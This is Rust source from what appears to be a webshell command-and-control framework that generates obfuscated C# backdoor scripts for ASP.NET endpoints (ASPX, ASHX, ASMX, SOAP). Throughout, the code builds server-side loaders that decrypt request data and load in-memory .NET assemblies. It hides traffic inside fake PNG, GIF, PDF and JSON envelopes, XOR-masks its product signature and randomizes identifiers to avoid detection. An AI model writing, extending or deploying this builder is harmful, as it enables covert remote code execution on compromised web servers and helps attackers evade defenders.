//! Self-developed C# (.NET Framework) payload code generator for ASPX / ASHX / ASMX / SOAP.
//!
//! Mirrors the Java generator pipeline (`wsnext_c2`): the same resolved [`C2Inputs`]
//! (chain steps, keys, carrier, envelope) drive the request channel, decryption chain,
//! response encryption chain and response envelope. Chain helpers live in
//! `assets/runtime/csharp/steps/*.properties` as C# methods; the compiled .NET runtime
//! Runtime assemblies are NOT embedded in the generated script: the Rust driver sends
//! WSN1-format bootstrap frames (core DLL first, then per-module DLLs on first use) with
//! the request that needs them; the script loads them into a static delegate per
//! AppDomain and caches them. The magic is matched by numeric bytes and loader identifiers
//! are randomized per generation, mirroring the JSP dynamic loader.

use std::collections::HashSet;

use ws_core::{Result, WsError};
use ws_traffic::{ChainStep, RequestCarrierKind, ResponseChannelKind};

use crate::generator::GenerateOutput;
use crate::wsnext_c2::{
    build_profile_inputs, build_simple_inputs, check_supported_steps, find_sub, split_bytes_token,
    split_str_token, C2Inputs, CHANNEL_TOKEN,
};
use ws_traffic::C2Profile;

fn embedded_step(step: &str) -> Option<&'static str> {
    match step {
        "aes128" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/aes128.properties"
        )),
        "aes256" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/aes256.properties"
        )),
        "base64" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/base64.properties"
        )),
        "datauri" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/datauri.properties"
        )),
        "form" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/form.properties"
        )),
        "gifdata" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/gifdata.properties"
        )),
        "gzip" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/gzip.properties"
        )),
        "hex" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/hex.properties"
        )),
        "json" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/json.properties"
        )),
        "pdfstream" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/pdfstream.properties"
        )),
        "pngidat" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/pngidat.properties"
        )),
        "rc4" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/rc4.properties"
        )),
        "url" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/url.properties"
        )),
        "xml" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/xml.properties"
        )),
        "xor" => Some(include_str!(
            "../../../assets/runtime/csharp/steps/xor.properties"
        )),
        _ => None,
    }
}

struct CsStep {
    encryption_method: String,
    decryption_method: String,
    encryption_call: String,
    decryption_call: String,
}

fn load_step(step: &str) -> Result<CsStep> {
    let text = embedded_step(step).ok_or_else(|| {
        WsError::Generator(format!("unsupported chain step for C# generator: {step}"))
    })?;
    let mut s = CsStep {
        encryption_method: String::new(),
        decryption_method: String::new(),
        encryption_call: String::new(),
        decryption_call: String::new(),
    };
    for line in text.lines() {
        let line = line.trim_end_matches('\r');
        let Some((k, v)) = line.split_once('=') else {
            continue;
        };
        match k.trim() {
            "encryptionMethod" => s.encryption_method = v.to_string(),
            "decryptionMethod" => s.decryption_method = v.to_string(),
            "encryptionCallMethod" => s.encryption_call = v.to_string(),
            "decryptionCallMethod" => s.decryption_call = v.to_string(),
            _ => {}
        }
    }
    Ok(s)
}

pub(crate) fn cs_bytes(data: &[u8]) -> String {
    if data.is_empty() {
        return "new byte[0]".to_string();
    }
    let mut out = String::from("new byte[]{");
    for (i, b) in data.iter().enumerate() {
        if i > 0 {
            out.push(',');
        }
        out.push_str(&(*b as i8).to_string());
    }
    out.push('}');
    out
}

pub(crate) fn cstr(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for ch in s.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            _ => out.push(ch),
        }
    }
    out
}

/// C# expression for the bind key. Literal strings containing a known product signature
/// (`wsnext`) are built from a byte array so the plaintext never appears in the payload.
pub(crate) const CS_STR_MASK: u8 = 0x6d;

pub(crate) fn cs_masked_str_expr(text: &str, mask: u8) -> String {
    let vals: Vec<String> = text
        .as_bytes()
        .iter()
        .map(|b| ((*b) ^ mask).to_string())
        .collect();
    format!("dS(new int[]{{{}}}, {})", vals.join(","), mask)
}

fn bind_key_expr(bind_key: &str) -> String {
    if bind_key.to_ascii_lowercase().contains("wsnext") {
        return cs_masked_str_expr(bind_key, CS_STR_MASK);
    }
    format!("\"{}\"", cstr(bind_key))
}

fn fill_keys(code: &str, keys: &ws_traffic::ResolvedChainKeys) -> String {
    code.replace("{xorKeyB}", &cs_bytes(&keys.xor_key))
        .replace("{rc4KeyB}", &cs_bytes(&keys.rc4_key))
        .replace("{aes128KeyB}", &cs_bytes(&keys.aes128_key))
        .replace("{aes256KeyB}", &cs_bytes(&keys.aes256_key))
        .replace("{aes256IVB}", &cs_bytes(&keys.aes256_iv))
        .replace("{bindKeyS}", &bind_key_expr(&keys.bind_key))
}

/// Runtime helper methods available to every generated class / step snippet.
const CS_HELPER_DS: &str = r#"public static string dS(int[] a,int k){byte[] b=new byte[a.Length]; for(int i=0;i<a.Length;i++) b[i]=(byte)((a[i]&0xff)^k); return System.Text.Encoding.UTF8.GetString(b);}"#;
const CS_HELPER_UTF8: &str =
    r#"public static byte[] utf8(string s){return System.Text.Encoding.UTF8.GetBytes(s);}"#;
const CS_HELPER_UTF8S: &str =
    r#"public static string utf8s(byte[] d){return System.Text.Encoding.UTF8.GetString(d);}"#;
const CS_HELPER_HEX_VAL: &str = r#"public static int HexVal(int c){if(c>='0'&&c<='9')return c-'0'; if(c>='a'&&c<='f')return c-'a'+10; if(c>='A'&&c<='F')return c-'A'+10; return -1;}"#;
const CS_HELPER_PERCENT_ENCODE: &str = r#"public static string PercentEncode(byte[] data){System.Text.StringBuilder sb=new System.Text.StringBuilder(data.Length*2); for(int i=0;i<data.Length;i++){int b=data[i]&0xff; bool keep=(b>='a'&&b<='z')||(b>='A'&&b<='Z')||(b>='0'&&b<='9')||b=='-'||b=='_'||b=='.'||b=='~'; if(keep){sb.Append((char)b);}else{sb.Append('%'); sb.Append(b.ToString("X2"));}} return sb.ToString();}"#;
const CS_HELPER_PERCENT_DECODE: &str = r#"public static byte[] PercentDecode(string s){System.IO.MemoryStream bos=new System.IO.MemoryStream(); for(int i=0;i<s.Length;i++){int b=(int)s[i]&0xff; if(b=='%'&&i+2<s.Length){int hi=HexVal(s[i+1]); int lo=HexVal(s[i+2]); if(hi>=0&&lo>=0){bos.WriteByte((byte)((hi<<4)|lo)); i+=2; continue;}} bos.WriteByte((byte)b);} return bos.ToArray();}"#;
const CS_HELPER_JSON_ESCAPE: &str = r#"public static string jsonEscape(string s){System.Text.StringBuilder sb=new System.Text.StringBuilder(); for(int i=0;i<s.Length;i++){char c=s[i]; if(c=='"')sb.Append("\\\""); else if(c=='\\')sb.Append("\\\\"); else if(c=='\n')sb.Append("\\n"); else if(c=='\r')sb.Append("\\r"); else if(c=='\t')sb.Append("\\t"); else sb.Append(c);} return sb.ToString();}"#;
const CS_HELPER_PNG_CHUNK: &str = r#"public static void PngChunk(System.IO.MemoryStream o,string t,byte[] d){byte[] tb=System.Text.Encoding.ASCII.GetBytes(t); o.Write(new byte[]{(byte)(d.Length>>24),(byte)(d.Length>>16),(byte)(d.Length>>8),(byte)d.Length},0,4); o.Write(tb,0,4); o.Write(d,0,d.Length); uint crc=0xFFFFFFFF; for(int i=0;i<tb.Length;i++){crc^=tb[i]; for(int k=0;k<8;k++){crc=(crc>>1)^(0xEDB88320&(0-(crc&1)));}} for(int i=0;i<d.Length;i++){crc^=d[i]; for(int k=0;k<8;k++){crc=(crc>>1)^(0xEDB88320&(0-(crc&1)));}} crc=~crc; o.Write(new byte[]{(byte)(crc>>24),(byte)(crc>>16),(byte)(crc>>8),(byte)crc},0,4);}"#;
const CS_HELPER_PDF_WRITE: &str = r#"public static void PdfWrite(System.IO.MemoryStream o,string s){byte[] b=System.Text.Encoding.ASCII.GetBytes(s); o.Write(b,0,b.Length);}"#;
const CS_HELPER_FIND_BYTES: &str = r#"public static int FindBytes(byte[] hay,int from,byte[] needle){for(int i=from;i<=hay.Length-needle.Length;i++){bool ok=true; for(int j=0;j<needle.Length;j++){if(hay[i+j]!=needle[j]){ok=false; break;}} if(ok)return i;} return -1;}"#;
const CS_HELPER_GIF_EMIT: &str = r#"public static void GifEmit(System.Collections.Generic.List<byte> bits,ref int cur,ref int nbits,int code,int size){cur|=(code<<nbits); nbits+=size; while(nbits>=8){bits.Add((byte)(cur&0xFF)); cur>>=8; nbits-=8;}}"#;
const CS_HELPER_GIF_LZW_ENCODE: &str = r#"public static byte[] GifLzwEncode(byte[] data){System.Collections.Generic.List<byte> bits=new System.Collections.Generic.List<byte>(); int cur=0,nbits=0; int clear=256,eoi=257,next=258,size=9; System.Collections.Generic.Dictionary<int,int> dict=new System.Collections.Generic.Dictionary<int,int>(); GifEmit(bits,ref cur,ref nbits,clear,size); int w=data[0]; for(int k=1;k<data.Length;k++){int key=(w<<8)|data[k]; int c; if(dict.TryGetValue(key,out c)){w=c;} else {GifEmit(bits,ref cur,ref nbits,w,size); if(next<4096){dict[key]=next; next++; if(next==(1<<size)+1&&size<12){size++;}} else {GifEmit(bits,ref cur,ref nbits,clear,size); dict.Clear(); next=258; size=9;} w=data[k];}} GifEmit(bits,ref cur,ref nbits,w,size); GifEmit(bits,ref cur,ref nbits,eoi,size); if(nbits>0){bits.Add((byte)(cur&0xFF));} return bits.ToArray();}"#;
const CS_HELPER_GIF_LZW_DECODE: &str = r#"public static byte[] GifLzwDecode(int minCodeSize,byte[] data){int clear=1<<minCodeSize,eoi=clear+1,baseLen=clear+2; System.Collections.Generic.List<byte[]> dict=new System.Collections.Generic.List<byte[]>(); for(int i=0;i<256;i++){dict.Add(new byte[]{(byte)i});} dict.Add(new byte[0]); dict.Add(new byte[0]); int codeSize=minCodeSize+1,nextCode=eoi+1,bitpos=0; byte[] prev=null; System.IO.MemoryStream outb=new System.IO.MemoryStream(); while(bitpos+codeSize<=data.Length*8){int code=0; for(int i=0;i<codeSize;i++){int p=bitpos+i; int bit=(data[p/8]>>(p%8))&1; code|=(bit<<i);} bitpos+=codeSize; if(code==clear){dict.RemoveRange(baseLen,dict.Count-baseLen); codeSize=minCodeSize+1; nextCode=eoi+1; prev=null; continue;} if(code==eoi){break;} byte[] entry; if(code<dict.Count){entry=dict[code];} else if(code==nextCode&&prev!=null){entry=new byte[prev.Length+1]; System.Buffer.BlockCopy(prev,0,entry,0,prev.Length); entry[prev.Length]=prev[0];} else {break;} outb.Write(entry,0,entry.Length); if(prev!=null&&nextCode<4096){byte[] ne=new byte[prev.Length+1]; System.Buffer.BlockCopy(prev,0,ne,0,prev.Length); ne[prev.Length]=entry[0]; dict.Add(ne); nextCode++; if(nextCode==(1<<codeSize)&&codeSize<12){codeSize++;}} prev=entry;} return outb.ToArray();}"#;
pub(crate) const CS_HELPER_READ_ALL_BYTES: &str = r#"public static byte[] ReadAllBytes(System.IO.Stream s){System.IO.MemoryStream ms=new System.IO.MemoryStream(); byte[] buf=new byte[4096]; int n; while((n=s.Read(buf,0,buf.Length))>0){ms.Write(buf,0,n);} return ms.ToArray();}"#;
const CS_HELPER_INDEX_OF_BYTES: &str = r#"public static int IndexOfBytes(byte[] h, byte[] n, int from){if(n.Length==0)return from<=h.Length?from:-1; for(int i=Math.Max(0,from);i<=h.Length-n.Length;i++){bool ok=true; for(int j=0;j<n.Length;j++){if(h[i+j]!=n[j]){ok=false; break;}} if(ok)return i;} return -1;}"#;
const CS_HELPER_STRIP_BETWEEN: &str = r#"public static byte[] StripBetween(byte[] data, byte[] pre, byte[] suf){int start=0; if(pre.Length>0){int p=IndexOfBytes(data,pre,0); if(p<0)return data; start=p+pre.Length;} int end=data.Length; if(suf.Length>0){int p=IndexOfBytes(data,suf,start); if(p>=0)end=p;} if(end<start)return new byte[0]; byte[] o=new byte[end-start]; System.Buffer.BlockCopy(data,start,o,0,o.Length); return o;}"#;
const CS_HELPER_STRIP_APPENDS: &str = r#"public static byte[] StripAppends(byte[] data, int startLen, int endLen){int total=startLen+endLen; if(total<=0)return data; int n=data.Length-total; if(n<0)return data; byte[] o=new byte[n]; System.Buffer.BlockCopy(data,startLen,o,0,n); return o;}"#;
pub(crate) const CS_HELPER_COOKIE_VALUE: &str = r#"public static string CookieValue(HttpRequest r, string name){HttpCookie c=r.Cookies[name]; return c==null?"":c.Value;}"#;
const CS_HELPER_FORM_FIELD_BYTES: &str = r#"public static byte[] FormFieldBytes(string body, string name){if(body==null)return new byte[0]; string[] parts=body.Split('&'); for(int i=0;i<parts.Length;i++){int eq=parts[i].IndexOf('='); string k=eq>=0?parts[i].Substring(0,eq):parts[i]; string v=eq>=0?parts[i].Substring(eq+1):""; if(utf8s(PercentDecode(k))==name){return PercentDecode(v);}} return new byte[0];}"#;
const CS_HELPER_GUNZIP: &str = r#"public static byte[] Gunzip(byte[] gz){System.IO.Compression.GZipStream g=new System.IO.Compression.GZipStream(new System.IO.MemoryStream(gz),System.IO.Compression.CompressionMode.Decompress); System.IO.MemoryStream o=new System.IO.MemoryStream(); byte[] buf=new byte[8192]; int n; while((n=g.Read(buf,0,buf.Length))>0){o.Write(buf,0,n);} g.Close(); return o.ToArray();}"#;

pub(crate) fn build_cs_helpers(body: &str) -> String {
    let mut out = String::new();
    let mut add = |name: &str| {
        let line = match name {
            "utf8" => CS_HELPER_UTF8,
            "dS" => CS_HELPER_DS,
            "utf8s" => CS_HELPER_UTF8S,
            "HexVal" => CS_HELPER_HEX_VAL,
            "PercentEncode" => CS_HELPER_PERCENT_ENCODE,
            "PercentDecode" => CS_HELPER_PERCENT_DECODE,
            "jsonEscape" => CS_HELPER_JSON_ESCAPE,
            "PngChunk" => CS_HELPER_PNG_CHUNK,
            "PdfWrite" => CS_HELPER_PDF_WRITE,
            "FindBytes" => CS_HELPER_FIND_BYTES,
            "GifEmit" => CS_HELPER_GIF_EMIT,
            "GifLzwEncode" => CS_HELPER_GIF_LZW_ENCODE,
            "GifLzwDecode" => CS_HELPER_GIF_LZW_DECODE,
            "ReadAllBytes" => CS_HELPER_READ_ALL_BYTES,
            "IndexOfBytes" => CS_HELPER_INDEX_OF_BYTES,
            "StripBetween" => CS_HELPER_STRIP_BETWEEN,
            "StripAppends" => CS_HELPER_STRIP_APPENDS,
            "CookieValue" => CS_HELPER_COOKIE_VALUE,
            "FormFieldBytes" => CS_HELPER_FORM_FIELD_BYTES,
            "Gunzip" => CS_HELPER_GUNZIP,
            _ => "",
        };
        if !line.is_empty() {
            out.push_str(line);
            out.push('\n');
        }
    };
    let need_form = body.contains("FormFieldBytes(");
    let need_percent_decode = body.contains("PercentDecode(") || need_form;
    let need_percent_encode = body.contains("PercentEncode(");
    let need_strip_between = body.contains("StripBetween(");
    let need_index = need_strip_between || body.contains("IndexOfBytes(");
    let need_gif = body.contains("GifLzwEncode(") || body.contains("GifLzwDecode(");
    if body.contains("dS(") {
        add("dS");
    }
    if body.contains("utf8(") {
        add("utf8");
    }
    if body.contains("utf8s(") || need_form {
        add("utf8s");
    }
    if need_percent_decode {
        add("HexVal");
        add("PercentDecode");
    }
    if need_percent_encode {
        add("PercentEncode");
    }
    if body.contains("jsonEscape(") {
        add("jsonEscape");
    }
    if body.contains("PngChunk(") {
        add("PngChunk");
    }
    if body.contains("PdfWrite(") {
        add("PdfWrite");
    }
    if body.contains("FindBytes(") {
        add("FindBytes");
    }
    if need_gif {
        add("GifEmit");
        add("GifLzwEncode");
        add("GifLzwDecode");
    }
    if body.contains("ReadAllBytes(") {
        add("ReadAllBytes");
    }
    if need_index {
        add("IndexOfBytes");
    }
    if need_strip_between {
        add("StripBetween");
    }
    if body.contains("StripAppends(") {
        add("StripAppends");
    }
    if body.contains("CookieValue(") {
        add("CookieValue");
    }
    if need_form {
        add("FormFieldBytes");
    }
    if body.contains("Gunzip(") {
        add("Gunzip");
    }
    out
}

pub(crate) fn build_step_methods(inputs: &C2Inputs) -> Result<String> {
    let mut methods: Vec<String> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    for step in inputs.req_steps.iter().chain(inputs.resp_steps.iter()) {
        if matches!(step, ChainStep::Raw) {
            continue;
        }
        let snip = load_step(step.as_str())?;
        for part in [snip.encryption_method, snip.decryption_method] {
            let trimmed = part.trim();
            if trimmed.is_empty() {
                continue;
            }
            if seen.insert(trimmed.to_string()) {
                methods.push(fill_keys(trimmed, &inputs.keys));
            }
        }
    }
    Ok(methods.join("\n"))
}

pub(crate) fn build_request_decrypt(inputs: &C2Inputs) -> Result<String> {
    let mut out = String::new();
    for step in inputs.req_steps.iter().rev() {
        if matches!(step, ChainStep::Raw) {
            continue;
        }
        let snip = load_step(step.as_str())?;
        if snip.decryption_call.trim().is_empty() {
            continue;
        }
        out.push_str(&fill_keys(snip.decryption_call.trim(), &inputs.keys));
        out.push('\n');
    }
    Ok(out)
}

pub(crate) fn build_response_encrypt(inputs: &C2Inputs) -> Result<String> {
    let mut out = String::new();
    for step in inputs.resp_steps.iter() {
        if matches!(step, ChainStep::Raw) {
            continue;
        }
        let snip = load_step(step.as_str())?;
        if snip.encryption_call.trim().is_empty() {
            continue;
        }
        out.push_str(&fill_keys(snip.encryption_call.trim(), &inputs.keys));
        out.push('\n');
    }
    Ok(out)
}

/// Request carrier extraction for ASPX/ASHX (full HttpRequest available).
fn build_http_request_channel(inputs: &C2Inputs) -> Result<String> {
    let spec = &inputs.spec;
    let carrier = &inputs.carrier;
    let mut code = String::new();
    match carrier.kind {
        RequestCarrierKind::RawBody => {
            code.push_str("Request.InputStream.Position = 0;\nbyte[] requestData = ReadAllBytes(Request.InputStream);\n");
            let template = if carrier.template.is_empty() {
                CHANNEL_TOKEN.as_bytes().to_vec()
            } else {
                carrier.template.as_bytes().to_vec()
            };
            let (pre, suf) = split_bytes_token(&template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(&pre),
                    cs_bytes(&suf)
                ));
            }
        }
        RequestCarrierKind::FormParam | RequestCarrierKind::UrlParam => {
            code.push_str(&format!(
                "string _carrier = Request.Form[\"{0}\"]; if (_carrier == null) _carrier = Request.QueryString[\"{0}\"]; if (_carrier == null) _carrier = \"\";\nbyte[] requestData = PercentDecode(_carrier);\n",
                cstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        RequestCarrierKind::QueryRaw => {
            code.push_str(
                "byte[] requestData = PercentDecode(Request.Url.Query.TrimStart('?'));\n",
            );
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        RequestCarrierKind::Header => {
            code.push_str(&format!(
                "byte[] requestData = PercentDecode(Request.Headers[\"{}\"] ?? \"\");\n",
                cstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        RequestCarrierKind::Cookie => {
            code.push_str(&format!(
                "byte[] requestData = PercentDecode(CookieValue(Request, \"{}\"));\n",
                cstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
    }
    let start_len = spec.request_channel_start.len();
    let end_len = spec.request_channel_end.len();
    if start_len + end_len > 0 {
        code.push_str(&format!(
            "requestData = StripAppends(requestData, {}, {});\n",
            start_len, end_len
        ));
    }
    Ok(code)
}

/// Request carrier extraction for SOAP/ASMX: the decoded base64 SOAP argument is the
/// HTTP body that `C2Profile::build_request` produced. Only raw-body and form carriers
/// can be carried inside the SOAP envelope.
fn build_soap_request_channel(inputs: &C2Inputs) -> Result<String> {
    let spec = &inputs.spec;
    let carrier = &inputs.carrier;
    let mut code = String::new();
    match carrier.kind {
        RequestCarrierKind::RawBody => {
            code.push_str("byte[] requestData = rawBody;\n");
            let template = if carrier.template.is_empty() {
                CHANNEL_TOKEN.as_bytes().to_vec()
            } else {
                carrier.template.as_bytes().to_vec()
            };
            let (pre, suf) = split_bytes_token(&template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(&pre),
                    cs_bytes(&suf)
                ));
            }
        }
        RequestCarrierKind::FormParam => {
            let (pre, suf) = split_str_token(&carrier.template);
            code.push_str(&format!(
                "byte[] requestData = FormFieldBytes(utf8s(rawBody), \"{}\");\n",
                cstr(&carrier.name)
            ));
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        other => {
            return Err(WsError::Generator(format!(
                "C# ASMX/SOAP container only supports raw-body and form-parameter carriers (got {other:?})"
            )));
        }
    }
    let start_len = spec.request_channel_start.len();
    let end_len = spec.request_channel_end.len();
    if start_len + end_len > 0 {
        code.push_str(&format!(
            "requestData = StripAppends(requestData, {}, {});\n",
            start_len, end_len
        ));
    }
    Ok(code)
}

pub(crate) fn random_cs_ident() -> String {
    let src = random_class_name();
    let mut out = String::with_capacity(src.len());
    for (i, ch) in src.chars().enumerate() {
        if i == 0 {
            out.push(ch.to_ascii_lowercase());
        } else {
            out.push(ch);
        }
    }
    out
}

pub(crate) fn unique_cs_ident(used: &mut Vec<String>) -> String {
    loop {
        let id = random_cs_ident();
        if !used.iter().any(|u| u == &id) {
            used.push(id.clone());
            return id;
        }
    }
}

fn build_runtime_loader(class_name: &str, dispatch_fn: &str, magic: [u8; 4]) -> String {
    let mut used = vec![class_name.to_string(), dispatch_fn.to_string()];
    let deleg = unique_cs_ident(&mut used);
    let field = unique_cs_ident(&mut used);
    let load_fn = unique_cs_ident(&mut used);
    let attach_field = unique_cs_ident(&mut used);
    r#"public delegate byte[] __DELEG__(byte[] data);
private static __DELEG__ __FIELD__;
private static System.Reflection.MethodInfo __ATTACH__;
private static __DELEG__ __LOADFN__(byte[] code){
  lock (typeof(__CLS__)) {
    __DELEG__ d = __FIELD__;
    if (d != null) return d;
    string tn = __TYPEEXPR__;
    string mn = __METHODOEXPR__;
    Type t = null;
    System.Reflection.Assembly[] loaded = AppDomain.CurrentDomain.GetAssemblies();
    for (int i = 0; i < loaded.Length; i++) {
      Type cand = loaded[i].GetType(tn, false);
      if (cand != null && cand.GetMethod(mn, System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static) != null) { t = cand; break; }
    }
    if (t == null) {
      System.Reflection.Assembly asm = System.Reflection.Assembly.Load(Gunzip(code));
      t = asm.GetType(tn, true);
    }
    System.Reflection.MethodInfo m = t.GetMethod(mn, System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
    d = (__DELEG__)Delegate.CreateDelegate(typeof(__DELEG__), m);
    __ATTACH__ = t.GetMethod(__ATTACHEXPR__, System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
    __FIELD__ = d;
    return d;
  }
}
private static byte[] __FN__(byte[] requestData){
  __DELEG__ d = __FIELD__;
  if (requestData != null && requestData.Length >= 8 && (requestData[0] & 0xff) == 0x__M0__ && (requestData[1] & 0xff) == 0x__M1__ && (requestData[2] & 0xff) == 0x__M2__ && (requestData[3] & 0xff) == 0x__M3__) {
    int n = (requestData[4] << 24) | (requestData[5] << 16) | (requestData[6] << 8) | requestData[7];
    if (n < 1 || n > 64) return null;
    int off = 8;
    System.Collections.Generic.List<byte[]> codes = new System.Collections.Generic.List<byte[]>();
    for (int i = 0; i < n; i++) {
      if (off + 4 > requestData.Length) return null;
      int nl = (requestData[off] << 24) | (requestData[off + 1] << 16) | (requestData[off + 2] << 8) | requestData[off + 3];
      off += 4;
      if (nl < 0 || off + nl + 4 > requestData.Length) return null;
      off += nl;
      int cl = (requestData[off] << 24) | (requestData[off + 1] << 16) | (requestData[off + 2] << 8) | requestData[off + 3];
      off += 4;
      if (cl < 1 || off + cl > requestData.Length) return null;
      byte[] code = new byte[cl];
      System.Buffer.BlockCopy(requestData, off, code, 0, cl);
      off += cl;
      codes.Add(code);
    }
    int start = 0;
    if (d == null) {
      if (codes.Count < 1) return null;
      d = __LOADFN__(codes[0]);
      start = 1;
    }
    for (int i = start; i < codes.Count; i++) {
      byte[] rawCode = Gunzip(codes[i]);
      if (start == 0 && i == 0 && HasCoreMarker(rawCode)) continue;
      System.Reflection.Assembly ext = System.Reflection.Assembly.Load(rawCode);
      if (__ATTACH__ != null) __ATTACH__.Invoke(null, new object[] { ext });
    }
    int rest = requestData.Length - off;
    if (rest < 2) return null;
    byte[] json = new byte[rest];
    System.Buffer.BlockCopy(requestData, off, json, 0, rest);
    return d(json);
  }
  if (d == null) return null;
  return d(requestData);
}
private static bool HasCoreMarker(byte[] b) {
  byte[] t = new byte[] { 113, 0, 55, 0, 76, 0, 50, 0, 120, 0, 86, 0, 57, 0, 109, 0, 78, 0, 52, 0, 107, 0, 82, 0, 56, 0, 115, 0, 84, 0, 49, 0 };
  if (b == null || b.Length < t.Length) return false;
  for (int i = 0; i + t.Length <= b.Length; i++) {
    bool ok = true;
    for (int j = 0; j < t.Length; j++) { if (b[i + j] != t[j]) { ok = false; break; } }
    if (ok) return true;
  }
  return false;
}
"#
    .replace("__TYPEEXPR__", &cs_masked_str_expr("Kx7Qm.Runtime", CS_STR_MASK))
    .replace("__METHODOEXPR__", &cs_masked_str_expr("Dispatch", CS_STR_MASK))
    .replace("__ATTACHEXPR__", &cs_masked_str_expr("Attach", CS_STR_MASK))
    .replace("__CLS__", class_name)
    .replace("__DELEG__", &deleg)
    .replace("__FIELD__", &field)
    .replace("__LOADFN__", &load_fn)
    .replace("__ATTACH__", &attach_field)
    .replace("__FN__", dispatch_fn)
    .replace("__M0__", &format!("{:02x}", magic[0]))
    .replace("__M1__", &format!("{:02x}", magic[1]))
    .replace("__M2__", &format!("{:02x}", magic[2]))
    .replace("__M3__", &format!("{:02x}", magic[3]))
}

/// Profile-declared response Content-Type (if any), used to set `Response.ContentType`
/// instead of the generic octet-stream default.
pub(crate) fn profile_content_type(inputs: &C2Inputs) -> Option<String> {
    inputs
        .spec
        .response_headers
        .iter()
        .find(|(k, v)| k.eq_ignore_ascii_case("content-type") && !v.contains(CHANNEL_TOKEN))
        .map(|(_, v)| v.clone())
}

fn build_response_headers(inputs: &C2Inputs) -> String {
    let spec = &inputs.spec;
    let mut code = String::new();
    let channel_header = match &spec.response_channel {
        ResponseChannelKind::Header(name) => Some(name.clone()),
        _ => None,
    };
    let channel_cookie = match &spec.response_channel {
        ResponseChannelKind::Cookie(name) => Some(name.clone()),
        _ => None,
    };
    for (k, v) in &spec.response_headers {
        if channel_header
            .as_deref()
            .is_some_and(|n| n.eq_ignore_ascii_case(k))
            || v.contains(CHANNEL_TOKEN)
            || k.eq_ignore_ascii_case("content-type")
        {
            continue;
        }
        code.push_str(&format!(
            "    Response.AddHeader(\"{}\", \"{}\");\n",
            cstr(k),
            cstr(v)
        ));
    }
    for (k, v) in &spec.response_cookies {
        if channel_cookie
            .as_deref()
            .is_some_and(|n| n.eq_ignore_ascii_case(k))
            || v.contains(CHANNEL_TOKEN)
        {
            continue;
        }
        code.push_str(&format!(
            "    Response.AddHeader(\"Set-Cookie\", \"{}={}; Path=/\");\n",
            cstr(k),
            cstr(v)
        ));
    }
    if spec.response_code != 0 && spec.response_code != 200 {
        code.push_str(&format!(
            "    Response.StatusCode = {};\n",
            spec.response_code
        ));
    }
    code
}

pub(crate) fn channel_start_end(inputs: &C2Inputs) -> (Vec<u8>, Vec<u8>) {
    let spec = &inputs.spec;
    if matches!(spec.response_channel, ResponseChannelKind::Body) {
        let pos = find_sub(&spec.response_body, CHANNEL_TOKEN.as_bytes()).unwrap_or(0);
        let mut prefix = spec.response_body_start.clone();
        prefix.extend_from_slice(&spec.response_body[..pos]);
        let mut suffix = spec.response_body[pos + CHANNEL_TOKEN.len()..].to_vec();
        suffix.extend_from_slice(&spec.response_body_end);
        (prefix, suffix)
    } else {
        (Vec::new(), Vec::new())
    }
}

pub(crate) fn wrap_channel_code(inputs: &C2Inputs) -> String {
    let spec = &inputs.spec;
    let mut code = String::new();
    if spec.response_channel_start.is_empty() && spec.response_channel_end.is_empty() {
        return code;
    }
    code.push_str("System.IO.MemoryStream _chOut = new System.IO.MemoryStream();\n");
    if !spec.response_channel_start.is_empty() {
        code.push_str(&format!(
            "_chOut.Write({}, 0, {});\n",
            cs_bytes(&spec.response_channel_start),
            spec.response_channel_start.len()
        ));
    }
    code.push_str(
        "if (responseData != null) _chOut.Write(responseData, 0, responseData.Length);\n",
    );
    if !spec.response_channel_end.is_empty() {
        code.push_str(&format!(
            "_chOut.Write({}, 0, {});\n",
            cs_bytes(&spec.response_channel_end),
            spec.response_channel_end.len()
        ));
    }
    code.push_str("responseData = _chOut.ToArray();\n");
    code
}

/// Build the shared class members (without container wrapper).
